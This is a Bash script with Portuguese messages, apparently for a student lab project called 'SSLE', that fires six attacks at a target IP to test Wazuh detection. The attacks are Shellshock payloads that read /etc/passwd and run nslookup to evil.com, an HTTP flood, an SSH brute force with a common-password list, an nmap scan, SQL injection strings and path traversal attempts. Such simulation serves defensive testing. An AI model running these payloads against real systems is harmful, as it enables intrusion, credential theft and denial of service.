#!/bin/bash
#
# Script de Simulação de Ataques - Projeto SSLE
# Para testar os sistemas de deteção e mitigação
#

set -e

# Cores
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m'

log_info() {
    echo -e "${GREEN}[INFO]${NC} $1"
}

log_warn() {
    echo -e "${YELLOW}[WARN]${NC} $1"
}

log_attack() {
    echo -e "${RED}[ATTACK]${NC} $1"
}

log_result() {
    echo -e "${BLUE}[RESULT]${NC} $1"
}

# =============================================================================
# ATAQUE 1: Shellshock
# =============================================================================

attack_shellshock() {
    local TARGET=$1
    
    log_attack "Iniciando ataque Shellshock contra ${TARGET}"
    
    echo ""
    echo "Descrição do ataque:"
    echo "  CVE-2014-6271 - Bash Remote Code Execution"
    echo "  O ataque explora uma vulnerabilidade no Bash através do User-Agent HTTP"
    echo ""
    
    log_attack "Enviando payload malicioso..."
    
    # Payload 1: Ler /etc/passwd
    log_attack "Payload 1: Tentativa de ler /etc/passwd"
    curl -A "() { :; }; /bin/cat /etc/passwd" \
         "http://${TARGET}/" \
         -o /dev/null -s -w "  Status: %{http_code}, Time: %{time_total}s\n"
    
    sleep 1
    
    # Payload 2: Whoami
    log_attack "Payload 2: Tentativa de executar whoami"
    curl -A "() { :; }; /bin/whoami" \
         "http://${TARGET}/" \
         -o /dev/null -s -w "  Status: %{http_code}, Time: %{time_total}s\n"
    
    sleep 1
    
    # Payload 3: DNS exfiltration (simulação)
    log_attack "Payload 3: Tentativa de DNS exfiltration"
    curl -A "() { :; }; /usr/bin/nslookup evil.com" \
         "http://${TARGET}/" \
         -o /dev/null -s -w "  Status: %{http_code}, Time: %{time_total}s\n"
    
    echo ""
    log_result "Ataque Shellshock concluído"
    log_result "Verificar Wazuh Dashboard para deteção"
    log_result "Verificar se IP foi bloqueado automaticamente"
    echo ""
}

# =============================================================================
# ATAQUE 2: HTTP Flood (DDoS)
# =============================================================================

attack_http_flood() {
    local TARGET=$1
    local REQUESTS=${2:-100}
    local CONCURRENCY=${3:-10}
    
    log_attack "Iniciando HTTP Flood contra ${TARGET}"
    
    echo ""
    echo "Descrição do ataque:"
    echo "  HTTP Flood / Application Layer DDoS"
    echo "  Múltiplos requests simultâneos para sobrecarregar o serviço"
    echo "  Requests: ${REQUESTS}, Concorrência: ${CONCURRENCY}"
    echo ""
    
    if ! command -v ab &> /dev/null; then
        log_warn "Apache Bench (ab) não encontrado. A instalar..."
        sudo apt install -y apache2-utils
    fi
    
    log_attack "Enviando ${REQUESTS} requests com concorrência ${CONCURRENCY}..."
    ab -n "${REQUESTS}" -c "${CONCURRENCY}" "http://${TARGET}/" 2>&1 | grep -E "(Requests per second|Time per request|Failed requests)"
    
    echo ""
    log_result "HTTP Flood concluído"
    log_result "Verificar Wazuh para deteção de alta frequência de requests"
    log_result "Verificar métricas de CPU/memória no Prometheus"
    echo ""
}

# =============================================================================
# ATAQUE 3: Brute Force SSH
# =============================================================================

attack_ssh_bruteforce() {
    local TARGET=$1
    local USERNAME=${2:-root}
    local ATTEMPTS=${3:-10}
    
    log_attack "Iniciando SSH Brute Force contra ${TARGET}"
    
    echo ""
    echo "Descrição do ataque:"
    echo "  SSH Brute Force - Tentativas de login com passwords comuns"
    echo "  Username: ${USERNAME}, Attempts: ${ATTEMPTS}"
    echo ""
    
    local PASSWORDS=(
        "password"
        "123456"
        "admin"
        "root"
        "toor"
        "letmein"
        "qwerty"
        "password123"
        "admin123"
        "root123"
    )
    
    log_attack "Tentando passwords comuns..."
    
    for i in $(seq 1 "${ATTEMPTS}"); do
        local PASSWORD="${PASSWORDS[$((RANDOM % ${#PASSWORDS[@]}))]}"
        
        echo -n "  Tentativa ${i}/${ATTEMPTS}: ${USERNAME}:${PASSWORD} ... "
        
        timeout 3 sshpass -p "${PASSWORD}" ssh -o StrictHostKeyChecking=no \
                "${USERNAME}@${TARGET}" "echo success" 2>/dev/null && \
            echo -e "${GREEN}SUCCESS${NC}" || \
            echo -e "${RED}FAILED${NC}"
        
        sleep 0.5
    done
    
    echo ""
    log_result "SSH Brute Force concluído"
    log_result "Verificar Wazuh para deteção de múltiplas falhas de autenticação"
    log_result "Verificar se IP foi bloqueado"
    echo ""
}

# =============================================================================
# ATAQUE 4: Port Scan
# =============================================================================

attack_port_scan() {
    local TARGET=$1
    
    log_attack "Iniciando Port Scan contra ${TARGET}"
    
    echo ""
    echo "Descrição do ataque:"
    echo "  TCP Port Scan - Reconhecimento de serviços ativos"
    echo "  Portas: 1-1024 (common ports)"
    echo ""
    
    if ! command -v nmap &> /dev/null; then
        log_warn "nmap não encontrado. A instalar..."
        sudo apt install -y nmap
    fi
    
    log_attack "Scanning..."
    nmap -p 1-1024 -T4 "${TARGET}" | grep -E "(open|filtered)"
    
    echo ""
    log_result "Port Scan concluído"
    log_result "Verificar logs de firewall para múltiplas tentativas de conexão"
    echo ""
}

# =============================================================================
# ATAQUE 5: SQL Injection (simulação)
# =============================================================================

attack_sql_injection() {
    local TARGET=$1
    
    log_attack "Iniciando SQL Injection contra ${TARGET}"
    
    echo ""
    echo "Descrição do ataque:"
    echo "  SQL Injection - Tentativa de injeção através de parâmetros URL"
    echo "  Payloads comuns: ' OR '1'='1, UNION SELECT, etc."
    echo ""
    
    local PAYLOADS=(
        "' OR '1'='1"
        "' OR '1'='1' --"
        "admin' --"
        "' UNION SELECT NULL--"
        "1' ORDER BY 1--"
        "' OR 1=1--"
    )
    
    log_attack "Enviando payloads SQLi..."
    
    for payload in "${PAYLOADS[@]}"; do
        encoded=$(python3 -c "import urllib.parse; print(urllib.parse.quote('${payload}'))")
        echo "  Payload: ${payload}"
        curl -s "http://${TARGET}/login.php?user=${encoded}&pass=test" \
             -o /dev/null -w "    Status: %{http_code}\n"
        sleep 0.5
    done
    
    echo ""
    log_result "SQL Injection simulado"
    log_result "Verificar Wazuh para deteção de patterns SQLi nos logs"
    echo ""
}

# =============================================================================
# ATAQUE 6: Directory Traversal
# =============================================================================

attack_directory_traversal() {
    local TARGET=$1
    
    log_attack "Iniciando Directory Traversal contra ${TARGET}"
    
    echo ""
    echo "Descrição do ataque:"
    echo "  Path Traversal - Tentativa de aceder ficheiros do sistema"
    echo ""
    
    local PATHS=(
        "../../../etc/passwd"
        "....//....//....//etc/passwd"
        "..%2f..%2f..%2fetc%2fpasswd"
        "..//..//..//etc//passwd"
    )
    
    log_attack "Tentando acessar /etc/passwd..."
    
    for path in "${PATHS[@]}"; do
        echo "  Path: ${path}"
        curl -s "http://${TARGET}/${path}" \
             -o /dev/null -w "    Status: %{http_code}\n"
        sleep 0.5
    done
    
    echo ""
    log_result "Directory Traversal concluído"
    log_result "Verificar logs para deteção de patterns path traversal"
    echo ""
}

# =============================================================================
# MENU PRINCIPAL
# =============================================================================

show_menu() {
    echo "========================================"
    echo "  Simulador de Ataques - Projeto SSLE"
    echo "========================================"
    echo ""
    echo "Ataques disponíveis:"
    echo ""
    echo "  1) Shellshock (CVE-2014-6271)"
    echo "  2) HTTP Flood (DDoS)"
    echo "  3) SSH Brute Force"
    echo "  4) Port Scan"
    echo "  5) SQL Injection (simulação)"
    echo "  6) Directory Traversal"
    echo "  7) Todos os ataques (sequencial)"
    echo "  0) Sair"
    echo ""
}

main() {
    if [ $# -eq 0 ]; then
        echo "Uso: $0 <target_ip>"
        echo ""
        echo "Exemplo: $0 10.100.0.20"
        exit 1
    fi
    
    local TARGET=$1
    
    # Verificar se target está acessível
    if ! ping -c 1 -W 1 "${TARGET}" &> /dev/null; then
        log_warn "Target ${TARGET} não responde a ping"
        read -p "Continuar mesmo assim? (y/n): " -n 1 -r
        echo ""
        if [[ ! $REPLY =~ ^[Yy]$ ]]; then
            exit 1
        fi
    fi
    
    while true; do
        show_menu
        read -p "Escolha uma opção: " choice
        echo ""
        
        case $choice in
            1)
                attack_shellshock "${TARGET}"
                ;;
            2)
                read -p "Número de requests (default: 100): " requests
                read -p "Concorrência (default: 10): " concurrency
                attack_http_flood "${TARGET}" "${requests:-100}" "${concurrency:-10}"
                ;;
            3)
                read -p "Username (default: root): " username
                read -p "Attempts (default: 10): " attempts
                attack_ssh_bruteforce "${TARGET}" "${username:-root}" "${attempts:-10}"
                ;;
            4)
                attack_port_scan "${TARGET}"
                ;;
            5)
                attack_sql_injection "${TARGET}"
                ;;
            6)
                attack_directory_traversal "${TARGET}"
                ;;
            7)
                log_info "Executando todos os ataques sequencialmente..."
                attack_shellshock "${TARGET}"
                sleep 5
                attack_http_flood "${TARGET}" 50 5
                sleep 5
                attack_port_scan "${TARGET}"
                sleep 5
                attack_sql_injection "${TARGET}"
                sleep 5
                attack_directory_traversal "${TARGET}"
                log_info "Todos os ataques concluídos!"
                ;;
            0)
                log_info "Saindo..."
                exit 0
                ;;
            *)
                log_warn "Opção inválida"
                ;;
        esac
        
        echo ""
        read -p "Pressiona Enter para continuar..."
        clear
    done
}

# Executar
main "$@"
